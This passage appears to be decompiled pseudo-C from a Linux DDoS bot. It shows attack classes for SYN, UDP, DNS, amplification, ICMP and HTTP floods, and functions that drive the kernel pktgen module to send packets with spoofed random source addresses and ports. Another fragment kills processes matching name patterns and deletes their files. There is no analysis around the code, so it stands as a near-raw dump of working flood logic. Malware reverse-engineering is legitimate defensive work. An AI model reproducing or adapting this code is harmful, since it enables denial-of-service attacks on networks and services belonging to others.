                    /* try { // try from 080783f4 to 08078410 has its CatchHandler @ 0807864d */
  std::string::~string(local_1c);
  std::operator+(local_18,(char *)local_58);
                    /* try { // try from 0807841f to 08078423 has its CatchHandler @ 08078429 */
  std::string::operator=(local_58,local_18);
                    /* try { // try from 0807844d to 08078562 has its CatchHandler @ 0807864d */
  std::string::~string(local_18);
  pcVar3 = (char *)std::string::c_str(local_58);
  local_14 = opendir(pcVar3);
  if (local_14 != (DIR *)0x0) {
    while (local_10 = readdir(local_14), local_10 != (dirent *)0x0) {
      if ((local_10->d_type >> 2 & 1) != 1) {
        pcVar3 = (char *)std::string::c_str(local_48);
        pcVar3 = strstr(local_10->d_name,pcVar3);
        if (pcVar3 == (char *)0x0) {
LAB_080784ef:
          pcVar3 = (char *)std::string::c_str(local_50);
          pcVar3 = strstr(local_10->d_name,pcVar3);
          if (pcVar3 != (char *)0x0) {
            pcVar3 = (char *)std::string::c_str(local_54);
            iVar4 = strcmp(local_10->d_name,pcVar3);
            if (iVar4 != 0) goto LAB_0807853b;
          }
          bVar1 = false;
        }
        else {
          pcVar3 = (char *)std::string::c_str(local_4c);
          iVar4 = strcmp(local_10->d_name,pcVar3);
          if (iVar4 == 0) goto LAB_080784ef;
LAB_0807853b:
          bVar1 = true;
        }
        if (bVar1) {
          std::operator+(local_5c,(char *)local_58);
                    /* try { // try from 0807856d to 08078590 has its CatchHandler @ 08078596 */
          pcVar3 = (char *)std::string::c_str(local_5c);
          KillPid(pcVar3);
          std::vector<std::string,std::allocator<std::string>>::push_back(local_44,local_5c);
                    /* try { // try from 080785ba to 08078614 has its CatchHandler @ 0807864d */
          std::string::~string(local_5c);
        }
      }
    }
    closedir(local_14);
    for (local_c = 0; uVar2 = local_c,
        uVar5 = std::vector<std::string,std::allocator<std::string>>::size(), uVar2 < uVar5;
        local_c = local_c + 1) {
      this = (string *)
             std::vector<std::string,std::allocator<std::string>>::operator[](local_44,local_c);
      pcVar3 = (char *)std::string::c_str(this);
      remove(pcVar3);
    }
  }
                    /* try { // try from 0807866e to 08078672 has its CatchHandler @ 08078690 */
  std::string::~string(local_58);
                    /* try { // try from 080786b1 to 080786b5 has its CatchHandler @ 080786d3 */
  std::string::~string(local_54);
                    /* try { // try from 080786f4 to 080786f8 has its CatchHandler @ 08078716 */
  std::string::~string(local_50);
                    /* try { // try from 08078737 to 0807873b has its CatchHandler @ 0807874b */
  std::string::~string(local_4c);
                    /* try { // try from 0807876c to 08078770 has its CatchHandler @ 08078776 */
  std::string::~string(local_48);
  std::vector<std::string,std::allocator<std::string>>::~vector(local_44);
  return;
}

// ---- StopAttack @ 0807e9ca ----

/* CThreadNormalAtkExcutor::StopAttack() */

void __thiscall CThreadNormalAtkExcutor::StopAttack(CThreadNormalAtkExcutor *this)

{
  this[0x34] = (CThreadNormalAtkExcutor)0x1;
  if (*(int *)(this + 0x118) != 0) {
    (**(code **)(**(int **)(this + 0x118) + 0x14))(*(undefined4 *)(this + 0x118));
  }
  CThreadCondition::Signal((CThreadCondition *)(this + 0xd0));
  return;
}

// ---- StopAttack @ 0807ee0e ----

/* CThreadAtkCtrl::StopAttack() */

void __thiscall CThreadAtkCtrl::StopAttack(CThreadAtkCtrl *this)

{
  this[0x38] = (CThreadAtkCtrl)0x1;
  CThreadCondition::Signal((CThreadCondition *)(this + 0x3c));
  return;
}

// ---- KCfgCfg @ 0807ff6a ----

/* CThreadKernelAtkExcutor::KCfgCfg(int) */

void __thiscall CThreadKernelAtkExcutor::KCfgCfg(CThreadKernelAtkExcutor *this,int param_1)

{
  byte bVar1;
  byte bVar2;
  byte bVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  CThreadKernelAtkExcutor CVar7;
  ushort uVar8;
  bool bVar9;
  char cVar10;
  char *pcVar11;
  undefined4 uVar12;
  string *psVar13;
  int iVar14;
  byte *pbVar15;
  uint uVar16;
  uint uVar17;
  uint local_44;
  vector<char,std::allocator<char>> local_38 [15];
  allocator<char> local_29;
  CUtility local_28 [4];
  CUtility local_24 [4];
  uint local_20;
  uint local_1c;
  uint local_18;
  uint local_14;
  
  std::allocator<char>::allocator();
                    /* try { // try from 0807ff91 to 0807ff95 has its CatchHandler @ 0807ff9b */
  std::vector<char,std::allocator<char>>::vector<int>(local_38,0x100,0,&local_29);
  std::allocator<char>::~allocator(&local_29);
  pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
  sprintf(pcVar11,"/proc/net/pktgen/eth%d",param_1);
  if ((param_1 < 0) ||
     (cVar10 = std::
               vector<std::pair<std::string,unsigned_short>,std::allocator<std::pair<std::string,unsigned_short>>>
               ::empty(), cVar10 != '\0')) {
    bVar9 = true;
  }
  else {
    bVar9 = false;
  }
  if (bVar9) {
    pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
                    /* try { // try from 0808003e to 080801cc has its CatchHandler @ 0808070d */
    KWriteCmd(this,pcVar11,"");
  }
  else {
    pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
    KWriteCmd(this,pcVar11,"count 0");
    pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
    KWriteCmd(this,pcVar11,"clone_skb 0");
    pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
    KWriteCmd(this,pcVar11,"delay 0");
    pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
    KWriteCmd(this,pcVar11,"TXSIZE_RND");
    uVar12 = *(undefined4 *)(this + 0xac);
    pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
    KWriteCmd(this,pcVar11,"min_pkt_size %d",uVar12);
    uVar12 = *(undefined4 *)(this + 0xb0);
    pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
    KWriteCmd(this,pcVar11,"max_pkt_size %d",uVar12);
    if ((*(int *)(this + 100) == 0) || (*(int *)(this + 100) == 3)) {
      local_20 = *(uint *)(this + 0x68);
      local_1c = local_20;
    }
    else if (*(int *)(this + 100) == 1) {
      local_20 = *(uint *)(this + 0x78);
      local_1c = *(uint *)(this + 0x74);
    }
    else if (*(int *)(this + 100) == 2) {
      local_20 = *(uint *)(this + 0x70);
      local_1c = *(uint *)(this + 0x6c);
    }
    pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
    KWriteCmd(this,pcVar11,"IPSRC_RND",uVar12);
    CUtility::IP2String(local_28,local_20);
                    /* try { // try from 080801d7 to 08080200 has its CatchHandler @ 08080206 */
    uVar12 = std::string::c_str((string *)local_28);
    pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
    KWriteCmd(this,pcVar11,"src_min %s",uVar12);
                    /* try { // try from 0808022a to 08080240 has its CatchHandler @ 0808070d */
    std::string::~string((string *)local_28);
    CUtility::IP2String(local_24,local_1c);
                    /* try { // try from 0808024b to 08080274 has its CatchHandler @ 0808027a */
    uVar12 = std::string::c_str((string *)local_24);
    pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
    KWriteCmd(this,pcVar11,"src_max %s",uVar12);
                    /* try { // try from 0808029e to 08080707 has its CatchHandler @ 0808070d */
    std::string::~string((string *)local_24);
    pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
    KWriteCmd(this,pcVar11,"UDPSRC_RND");
    uVar8 = *(ushort *)(this + 0x7e);
    pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
    KWriteCmd(this,pcVar11,"udp_src_min %d",(uint)uVar8);
    uVar8 = *(ushort *)(this + 0x7c);
    pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
    KWriteCmd(this,pcVar11,"udp_src_max %d",(uint)uVar8);
    psVar13 = (string *)
              std::
              vector<std::pair<std::string,unsigned_short>,std::allocator<std::pair<std::string,unsigned_short>>>
              ::operator[]((vector<std::pair<std::string,unsigned_short>,std::allocator<std::pair<std::string,unsigned_short>>>
                            *)(this + 0xc4),0);
    uVar12 = std::string::c_str(psVar13);
    pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
    KWriteCmd(this,pcVar11,"dst %s",uVar12);
    iVar14 = std::
             vector<std::pair<std::string,unsigned_short>,std::allocator<std::pair<std::string,unsigned_short>>>
             ::operator[]((vector<std::pair<std::string,unsigned_short>,std::allocator<std::pair<std::string,unsigned_short>>>
                           *)(this + 0xc4),0);
    uVar8 = *(ushort *)(iVar14 + 4);
    pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
    KWriteCmd(this,pcVar11,"udp_dst_min %d",(uint)uVar8);
    iVar14 = std::
             vector<std::pair<std::string,unsigned_short>,std::allocator<std::pair<std::string,unsigned_short>>>
             ::operator[]((vector<std::pair<std::string,unsigned_short>,std::allocator<std::pair<std::string,unsigned_short>>>
                           *)(this + 0xc4),0);
    uVar8 = *(ushort *)(iVar14 + 4);
    pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
    KWriteCmd(this,pcVar11,"udp_dst_max %d",(uint)uVar8);
    iVar14 = CStatBase::GateMac((CStatBase *)g_statBase);
    bVar1 = *(byte *)(iVar14 + 5);
    iVar14 = CStatBase::GateMac((CStatBase *)g_statBase);
    bVar2 = *(byte *)(iVar14 + 4);
    iVar14 = CStatBase::GateMac((CStatBase *)g_statBase);
    bVar3 = *(byte *)(iVar14 + 3);
    iVar14 = CStatBase::GateMac((CStatBase *)g_statBase);
    bVar4 = *(byte *)(iVar14 + 2);
    iVar14 = CStatBase::GateMac((CStatBase *)g_statBase);
    bVar5 = *(byte *)(iVar14 + 1);
    pbVar15 = (byte *)CStatBase::GateMac((CStatBase *)g_statBase);
    bVar6 = *pbVar15;
    pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
    KWriteCmd(this,pcVar11,"dst_mac %02x:%02x:%02x:%02x:%02x:%02x",(uint)bVar6,(uint)bVar5,
              (uint)bVar4,(uint)bVar3,(uint)bVar2,(uint)bVar1);
    uVar16 = std::
             vector<std::pair<std::string,unsigned_short>,std::allocator<std::pair<std::string,unsigned_short>>>
             ::size();
    local_44 = (uint)(1 < uVar16);
    pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
    KWriteCmd(this,pcVar11,"is_multi %d",local_44);
    for (local_14 = 0; uVar16 = local_14,
        uVar17 = std::
                 vector<std::pair<std::string,unsigned_short>,std::allocator<std::pair<std::string,unsigned_short>>>
                 ::size(), uVar16 < uVar17; local_14 = local_14 + 1) {
      psVar13 = (string *)
                std::
                vector<std::pair<std::string,unsigned_short>,std::allocator<std::pair<std::string,unsigned_short>>>
                ::operator[]((vector<std::pair<std::string,unsigned_short>,std::allocator<std::pair<std::string,unsigned_short>>>
                              *)(this + 0xc4),local_14);
      uVar12 = std::string::c_str(psVar13);
      pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
      KWriteCmd(this,pcVar11,"multi_dst %s",uVar12);
    }
    local_18 = (uint)(byte)this[0x98];
    if ((local_18 == 0x23) || (local_18 == 0x24)) {
      local_18 = 0x21;
    }
    pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
    KWriteCmd(this,pcVar11,"pkt_type %d",local_18);
    uVar12 = std::string::c_str((string *)(this + 0xbc));
    pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
    KWriteCmd(this,pcVar11,"dns_domain %s",uVar12);
    CVar7 = this[0x99];
    pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
    KWriteCmd(this,pcVar11,"syn_flag %d",(uint)(byte)CVar7);
    CVar7 = this[0xa1];
    pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
    KWriteCmd(this,pcVar11,"is_dns_random %d",(uint)(byte)CVar7);
    uVar8 = *(ushort *)(this + 0xa2);
    pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
    KWriteCmd(this,pcVar11,"dns_type %d",(uint)uVar8);
    CVar7 = this[0xa4];
    pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
    KWriteCmd(this,pcVar11,"is_edns %d",(uint)(byte)CVar7);
    uVar8 = *(ushort *)(this + 0xa6);
    pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
    KWriteCmd(this,pcVar11,"edns_len %d",(uint)uVar8);
    CVar7 = this[0xa8];
    pcVar11 = (char *)std::vector<char,std::allocator<char>>::operator[](local_38,0);
    KWriteCmd(this,pcVar11,"is_edns_sec %d",(uint)(byte)CVar7);
  }
  std::vector<char,std::allocator<char>>::~vector(local_38);
  return;
}

// ---- KCfgDev @ 08080748 ----

/* CThreadKernelAtkExcutor::KCfgDev(int) */

void __thiscall CThreadKernelAtkExcutor::KCfgDev(CThreadKernelAtkExcutor *this,int param_1)

{
  char *pcVar1;
  vector<char,std::allocator<char>> local_18 [15];
  allocator<char> local_9;
  
  std::allocator<char>::allocator();
                    /* try { // try from 0808076d to 08080771 has its CatchHandler @ 08080777 */
  std::vector<char,std::allocator<char>>::vector<int>(local_18,0x100,0,&local_9);
  std::allocator<char>::~allocator(&local_9);
  pcVar1 = (char *)std::vector<char,std::allocator<char>>::operator[](local_18,0);
  sprintf(pcVar1,"/proc/net/pktgen/kpktgend_%d",param_1);
  if (param_1 < 0) {
    pcVar1 = (char *)std::vector<char,std::allocator<char>>::operator[](local_18,0);
                    /* try { // try from 080807f1 to 08080869 has its CatchHandler @ 0808086f */
    KWriteCmd(this,pcVar1,"rem_device_all");
  }
  else {
    pcVar1 = (char *)std::vector<char,std::allocator<char>>::operator[](local_18,0);
    KWriteCmd(this,pcVar1,"rem_device_all");
    pcVar1 = (char *)std::vector<char,std::allocator<char>>::operator[](local_18,0);
    KWriteCmd(this,pcVar1,"add_device eth%d",param_1);
    pcVar1 = (char *)std::vector<char,std::allocator<char>>::operator[](local_18,0);
    KWriteCmd(this,pcVar1,"max_before_softirq 10000");
  }
  std::vector<char,std::allocator<char>>::~vector(local_18);
  return;
}

// ---- ProcessMain @ 080808a6 ----

/* CThreadKernelAtkExcutor::ProcessMain() */

void __thiscall CThreadKernelAtkExcutor::ProcessMain(CThreadKernelAtkExcutor *this)

{
  bool bVar1;
  int iVar2;
  int local_14;
  __pid_t local_10;
  int local_c;
  int local_8;
  
  local_10 = fork();
  if (local_10 != 0) {
    local_14 = 0;
    if (this[0x34] != (CThreadKernelAtkExcutor)0x1) {
      CThreadCondition::Wait((CThreadCondition *)(this + 0xd0),*(int *)(this + 0xb8));
    }
    kill(local_10,9);
    waitpid(local_10,&local_14,0);
    return;
  }
  local_c = 0;
  local_10 = 0;
  while( true ) {
    if ((local_c < *(int *)(this + 0xb4)) &&
       (iVar2 = CStatBase::CpuNum((CStatBase *)g_statBase), local_c < iVar2)) {
      bVar1 = true;
    }
    else {
      bVar1 = false;
    }
    if (!bVar1) break;
    KCfgDev(this,local_c);
    local_c = local_c + 1;
  }
  local_8 = 0;
  while( true ) {
    if ((local_8 < *(int *)(this + 0xb4)) &&
       (iVar2 = CStatBase::CpuNum((CStatBase *)g_statBase), local_8 < iVar2)) {
      bVar1 = true;
    }
    else {
      bVar1 = false;
    }
    if (!bVar1) break;
    KCfgCfg(this,local_8);
    local_8 = local_8 + 1;
  }
  KWriteCmd(this,"/proc/net/pktgen/pgctrl","start");
  return;
}

// ---- CAttackBase @ 08081406 ----

/* CAttackBase::CAttackBase() */

void __thiscall CAttackBase::CAttackBase(CAttackBase *this)

{
  *(undefined ***)this = &PTR__CAttackBase_080ff308;
  return;
}

// ---- StopAttack @ 08081416 ----

/* CThreadKernelAtkExcutor::StopAttack() */

void __thiscall CThreadKernelAtkExcutor::StopAttack(CThreadKernelAtkExcutor *this)

{
  this[0x34] = (CThreadKernelAtkExcutor)0x1;
  CThreadCondition::Signal((CThreadCondition *)(this + 0xd0));
  return;
}

// ---- CAttackCc @ 08082a8e ----

/* CAttackCc::CAttackCc(CSubTask&) */

void __thiscall CAttackCc::CAttackCc(CAttackCc *this,CSubTask *param_1)

{
  allocator<CThreadHttpGet*> local_9;
  
  CAttackBase::CAttackBase((CAttackBase *)this);
  *(undefined ***)this = &PTR__CAttackCc_080ff228;
                    /* try { // try from 08082abb to 08082abf has its CatchHandler @ 08082b73 */
  CSubTask::CSubTask((CSubTask *)(this + 4),param_1);
  std::allocator<CThreadHttpGet*>::allocator();
  std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>::vector
            ((vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>> *)(this + 0x40),&local_9);
  std::allocator<CThreadHttpGet*>::~allocator(&local_9);
                    /* try { // try from 08082b01 to 08082b05 has its CatchHandler @ 08082b3e */
  CThreadCondition::CThreadCondition((CThreadCondition *)(this + 0x4c));
                    /* try { // try from 08082b17 to 08082b1b has its CatchHandler @ 08082b21 */
  CThreadCondition::InitCondition((int)(this + 0x4c),(char *)0x0);
  return;
}

// ---- CAttackIe @ 08082b9c ----

/* CAttackIe::CAttackIe(CSubTask&) */

void __thiscall CAttackIe::CAttackIe(CAttackIe *this,CSubTask *param_1)

{
  CAttackBase::CAttackBase((CAttackBase *)this);
  *(undefined ***)this = &PTR__CAttackIe_080ff2a8;
                    /* try { // try from 08082bc9 to 08082bcd has its CatchHandler @ 08082c35 */
  CSubTask::CSubTask((CSubTask *)(this + 4),param_1);
                    /* try { // try from 08082bdb to 08082bdf has its CatchHandler @ 08082c18 */
  CThreadCondition::CThreadCondition((CThreadCondition *)(this + 0x40));
                    /* try { // try from 08082bf1 to 08082bf5 has its CatchHandler @ 08082bfb */
  CThreadCondition::InitCondition((int)(this + 0x40),(char *)0x0);
  return;
}

// ---- CAttackTns @ 08082c5e ----

/* CAttackTns::CAttackTns(CSubTask&) */

void __thiscall CAttackTns::CAttackTns(CAttackTns *this,CSubTask *param_1)

{
  allocator<CThreadTns*> local_9;
  
  CAttackBase::CAttackBase((CAttackBase *)this);
  *(undefined ***)this = &PTR__CAttackTns_080ff268;
                    /* try { // try from 08082c8b to 08082c8f has its CatchHandler @ 08082d43 */
  CSubTask::CSubTask((CSubTask *)(this + 4),param_1);
  std::allocator<CThreadTns*>::allocator();
  std::vector<CThreadTns*,std::allocator<CThreadTns*>>::vector
            ((vector<CThreadTns*,std::allocator<CThreadTns*>> *)(this + 0x40),&local_9);
  std::allocator<CThreadTns*>::~allocator(&local_9);
                    /* try { // try from 08082cd1 to 08082cd5 has its CatchHandler @ 08082d0e */
  CThreadCondition::CThreadCondition((CThreadCondition *)(this + 0x4c));
                    /* try { // try from 08082ce7 to 08082ceb has its CatchHandler @ 08082cf1 */
  CThreadCondition::InitCondition((int)(this + 0x4c),(char *)0x0);
  return;
}

// ---- CPacketAttack @ 080831fe ----

/* CPacketAttack::CPacketAttack(bool, CSubTask&, CConfig&) */

void __thiscall
CPacketAttack::CPacketAttack(CPacketAttack *this,bool param_1,CSubTask *param_2,CConfig *param_3)

{
  allocator<char> local_9;
  
  CAttackBase::CAttackBase((CAttackBase *)this);
  *(undefined ***)this = &PTR__CPacketAttack_080fefe8;
  this[4] = (CPacketAttack)param_1;
                    /* try { // try from 0808323a to 0808323e has its CatchHandler @ 08083331 */
  CSubTask::CSubTask((CSubTask *)(this + 8),param_2);
                    /* try { // try from 0808324f to 08083253 has its CatchHandler @ 08083314 */
  CConfig::CConfig((CConfig *)(this + 0x44),param_3);
  *(undefined4 *)(this + 0xa0) = 0;
  std::allocator<char>::allocator();
  std::vector<char,std::allocator<char>>::vector
            ((vector<char,std::allocator<char>> *)(this + 0xa4),&local_9);
  std::allocator<char>::~allocator(&local_9);
  *(undefined4 *)(this + 0xb0) = 0;
  *(undefined4 *)(this + 0xcc) = 0;
  *(undefined4 *)(this + 0xd0) = 0;
                    /* try { // try from 080832d3 to 080832d7 has its CatchHandler @ 080832dd */
  std::vector<char,std::allocator<char>>::resize
            ((vector<char,std::allocator<char>> *)(this + 0xa4),0x800);
  return;
}

// ---- CAttackCompress @ 0808335a ----

/* CAttackCompress::CAttackCompress(bool, CSubTask&, CConfig&) */

void __thiscall
CAttackCompress::CAttackCompress
          (CAttackCompress *this,bool param_1,CSubTask *param_2,CConfig *param_3)

{
  allocator<CCompressPacket> local_5;
  
  CPacketAttack::CPacketAttack((CPacketAttack *)this,param_1,param_2,param_3);
  *(undefined ***)this = &PTR__CAttackCompress_080ff1a8;
  *(undefined4 *)(this + 0xd4) = 0;
  std::allocator<CCompressPacket>::allocator();
  std::vector<CCompressPacket,std::allocator<CCompressPacket>>::vector
            ((vector<CCompressPacket,std::allocator<CCompressPacket>> *)(this + 0xd8),&local_5);
  std::allocator<CCompressPacket>::~allocator(&local_5);
  return;
}

// ---- CAttackSyn @ 080833ce ----

/* CAttackSyn::CAttackSyn(bool, CSubTask&, CConfig&) */

void __thiscall
CAttackSyn::CAttackSyn(CAttackSyn *this,bool param_1,CSubTask *param_2,CConfig *param_3)

{
  CPacketAttack::CPacketAttack((CPacketAttack *)this,param_1,param_2,param_3);
  *(undefined ***)this = &PTR__CAttackSyn_080ff068;
  return;
}

// ---- CAttackUdp @ 080833fe ----

/* CAttackUdp::CAttackUdp(bool, CSubTask&, CConfig&) */

void __thiscall
CAttackUdp::CAttackUdp(CAttackUdp *this,bool param_1,CSubTask *param_2,CConfig *param_3)

{
  CPacketAttack::CPacketAttack((CPacketAttack *)this,param_1,param_2,param_3);
  *(undefined ***)this = &PTR__CAttackUdp_080ff028;
  return;
}

// ---- CAttackDns @ 0808342e ----

/* CAttackDns::CAttackDns(bool, CSubTask&, CConfig&) */

void __thiscall
CAttackDns::CAttackDns(CAttackDns *this,bool param_1,CSubTask *param_2,CConfig *param_3)

{
  allocator<CDnsDomain> local_5;
  
  CPacketAttack::CPacketAttack((CPacketAttack *)this,param_1,param_2,param_3);
  *(undefined ***)this = &PTR__CAttackDns_080ff0e8;
  *(undefined4 *)(this + 0xd4) = 0;
  *(undefined4 *)(this + 0xd8) = 0;
  *(undefined4 *)(this + 0xdc) = 0;
  std::allocator<CDnsDomain>::allocator();
  std::vector<CDnsDomain,std::allocator<CDnsDomain>>::vector
            ((vector<CDnsDomain,std::allocator<CDnsDomain>> *)(this + 0xe0),&local_5);
  std::allocator<CDnsDomain>::~allocator(&local_5);
  return;
}

// ---- CAttackAmp @ 080834bc ----

/* CAttackAmp::CAttackAmp(bool, CSubTask&, CConfig&) */

void __thiscall
CAttackAmp::CAttackAmp(CAttackAmp *this,bool param_1,CSubTask *param_2,CConfig *param_3)

{
  CPacketAttack::CPacketAttack((CPacketAttack *)this,param_1,param_2,param_3);
  *(undefined ***)this = &PTR__CAttackAmp_080ff128;
  *(undefined4 *)(this + 0xd4) = 0;
  *(undefined4 *)(this + 0xd8) = 0;
  *(undefined4 *)(this + 0xdc) = 0;
  return;
}

// ---- CAttackPrx @ 08083512 ----

/* CAttackPrx::CAttackPrx(bool, CSubTask&, CConfig&) */

void __thiscall
CAttackPrx::CAttackPrx(CAttackPrx *this,bool param_1,CSubTask *param_2,CConfig *param_3)

{
  allocator<CDnsDomain> local_5;
  
  CPacketAttack::CPacketAttack((CPacketAttack *)this,param_1,param_2,param_3);
  *(undefined ***)this = &PTR__CAttackPrx_080ff168;
  *(undefined4 *)(this + 0xd4) = 0;
  *(undefined4 *)(this + 0xd8) = 0;
  *(undefined4 *)(this + 0xdc) = 0;
  std::allocator<CDnsDomain>::allocator();
  std::vector<CDnsDomain,std::allocator<CDnsDomain>>::vector
            ((vector<CDnsDomain,std::allocator<CDnsDomain>> *)(this + 0xe0),&local_5);
  std::allocator<CDnsDomain>::~allocator(&local_5);
  return;
}

// ---- CAttackIcmp @ 080835a0 ----

/* CAttackIcmp::CAttackIcmp(bool, CSubTask&, CConfig&) */

void __thiscall
CAttackIcmp::CAttackIcmp(CAttackIcmp *this,bool param_1,CSubTask *param_2,CConfig *param_3)

{
  CPacketAttack::CPacketAttack((CPacketAttack *)this,param_1,param_2,param_3);
  *(undefined ***)this = &PTR__CAttackIcmp_080ff0a8;
  return;
}

// ---- CTcpAttack @ 080835d0 ----

/* CTcpAttack::CTcpAttack(CSubTask&) */

void __thiscall CTcpAttack::CTcpAttack(CTcpAttack *this,CSubTask *param_1)

{
  allocator<char> local_a;
  allocator<char> local_9;
  
  CAttackBase::CAttackBase((CAttackBase *)this);
  *(undefined ***)this = &PTR__CTcpAttack_080ff1e8;
                    /* try { // try from 080835fd to 08083601 has its CatchHandler @ 08083749 */
  CSubTask::CSubTask((CSubTask *)(this + 4),param_1);
  *(undefined4 *)(this + 0x40) = 0;
  std::allocator<char>::allocator();
  std::vector<char,std::allocator<char>>::vector
            ((vector<char,std::allocator<char>> *)(this + 0x44),&local_a);
  std::allocator<char>::~allocator(&local_a);
  std::allocator<char>::allocator();
  std::vector<char,std::allocator<char>>::vector
            ((vector<char,std::allocator<char>> *)(this + 0x50),&local_9);
  std::allocator<char>::~allocator(&local_9);
                    /* try { // try from 08083681 to 08083685 has its CatchHandler @ 080836fc */
  CThreadCondition::CThreadCondition((CThreadCondition *)(this + 0x5c));
  *(undefined4 *)(this + 0xa4) = 0;
                    /* try { // try from 080836a5 to 080836d6 has its CatchHandler @ 080836df */
  std::vector<char,std::allocator<char>>::resize
            ((vector<char,std::allocator<char>> *)(this + 0x44),0x800);
  std::vector<char,std::allocator<char>>::resize
            ((vector<char,std::allocator<char>> *)(this + 0x50),0x800);
  CThreadCondition::InitCondition((int)(this + 0x5c),(char *)0x0);
  return;
}

// ---- CThreadConnection @ 0808389c ----

/* CThreadConnection::CThreadConnection(void*, int, unsigned int) */

void __thiscall
CThreadConnection::CThreadConnection(CThreadConnection *this,void *param_1,int param_2,uint param_3)

{
  CThread::CThread((CThread *)this);
  *(undefined ***)this = &PTR__CThreadConnection_081054d0;
  *(void **)(this + 0x34) = param_1;
  *(int *)(this + 0x38) = param_2;
  *(uint *)(this + 0x3c) = param_3;
  *(undefined2 *)(this + 0x40) = 0;
  this[0x42] = (CThreadConnection)0x0;
  return;
}

// ---- CThreadConnection @ 080838e8 ----

/* CThreadConnection::CThreadConnection(void*, int, unsigned int) */

void __thiscall
CThreadConnection::CThreadConnection(CThreadConnection *this,void *param_1,int param_2,uint param_3)

{
  CThread::CThread((CThread *)this);
  *(undefined ***)this = &PTR__CThreadConnection_081054d0;
  *(void **)(this + 0x34) = param_1;
  *(int *)(this + 0x38) = param_2;
  *(uint *)(this + 0x3c) = param_3;
  *(undefined2 *)(this + 0x40) = 0;
  this[0x42] = (CThreadConnection)0x0;
  return;
}

// ---- ~CThreadConnection @ 08083934 ----
/* CThreadConnection::~CThreadConnection() */

void __thiscall CThreadConnection::~CThreadConnection(CThreadConnection *this)

{
  *(undefined ***)this = &PTR__CThreadConnection_081054d0;
                    /* try { // try from 0808394f to 08083953 has its CatchHandler @ 08083959 */
  CNetBase::Close(*(int *)(this + 0x38));
  CThread::~CThread((CThread *)this);
  return;
}

// ---- ~CThreadConnection @ 080839b2 ----
/* CThreadConnection::~CThreadConnection() */

void __thiscall CThreadConnection::~CThreadConnection(CThreadConnection *this)

{
  *(undefined ***)this = &PTR__CThreadConnection_081054d0;
                    /* try { // try from 080839cd to 080839d1 has its CatchHandler @ 080839d7 */
  CNetBase::Close(*(int *)(this + 0x38));
  CThread::~CThread((CThread *)this);
  return;
}

// ---- ~CThreadConnection @ 08083a30 ----

/* CThreadConnection::~CThreadConnection() */

void __thiscall CThreadConnection::~CThreadConnection(CThreadConnection *this)

{
  *(undefined ***)this = &PTR__CThreadConnection_081054d0;
                    /* try { // try from 08083a4b to 08083a4f has its CatchHandler @ 08083a55 */
  CNetBase::Close(*(int *)(this + 0x38));
  CThread::~CThread((CThread *)this);
  operator_delete(this);
  return;
}

// ---- CloseSocket @ 08083aec ----

/* CThreadConnection::CloseSocket() */

void __thiscall CThreadConnection::CloseSocket(CThreadConnection *this)

{
  CNetBase::Close(*(int *)(this + 0x38));
  return;
}

// ---- CThreadFXConnection @ 08083b06 ----

/* CThreadFXConnection::CThreadFXConnection(void*, char const*) */

void __thiscall
CThreadFXConnection::CThreadFXConnection(CThreadFXConnection *this,void *param_1,char *param_2)

{
  allocator<char> local_9;
  
  CThread::CThread((CThread *)this);
  *(undefined ***)this = &PTR__CThreadFXConnection_081054e8;
  *(void **)(this + 0x34) = param_1;
  std::allocator<char>::allocator();
                    /* try { // try from 08083b4f to 08083b53 has its CatchHandler @ 08083b59 */
  std::string::string((string *)(this + 0x38),param_2,&local_9);
  std::allocator<char>::~allocator(&local_9);
  *(undefined4 *)(this + 0x3c) = 0;
  *(undefined2 *)(this + 0x40) = 0;
  this[0x42] = (CThreadFXConnection)0x0;
  return;
}

// ---- CThreadFXConnection @ 08083bc4 ----

/* CThreadFXConnection::CThreadFXConnection(void*, char const*) */

void __thiscall
CThreadFXConnection::CThreadFXConnection(CThreadFXConnection *this,void *param_1,char *param_2)

{
  allocator<char> local_9;
  
  CThread::CThread((CThread *)this);
  *(undefined ***)this = &PTR__CThreadFXConnection_081054e8;
  *(void **)(this + 0x34) = param_1;
  std::allocator<char>::allocator();
                    /* try { // try from 08083c0d to 08083c11 has its CatchHandler @ 08083c17 */
  std::string::string((string *)(this + 0x38),param_2,&local_9);
  std::allocator<char>::~allocator(&local_9);
  *(undefined4 *)(this + 0x3c) = 0;
  *(undefined2 *)(this + 0x40) = 0;
  this[0x42] = (CThreadFXConnection)0x0;
  return;
}

// ---- ~CThreadFXConnection @ 08083c82 ----
/* CThreadFXConnection::~CThreadFXConnection() */

void __thiscall CThreadFXConnection::~CThreadFXConnection(CThreadFXConnection *this)

{
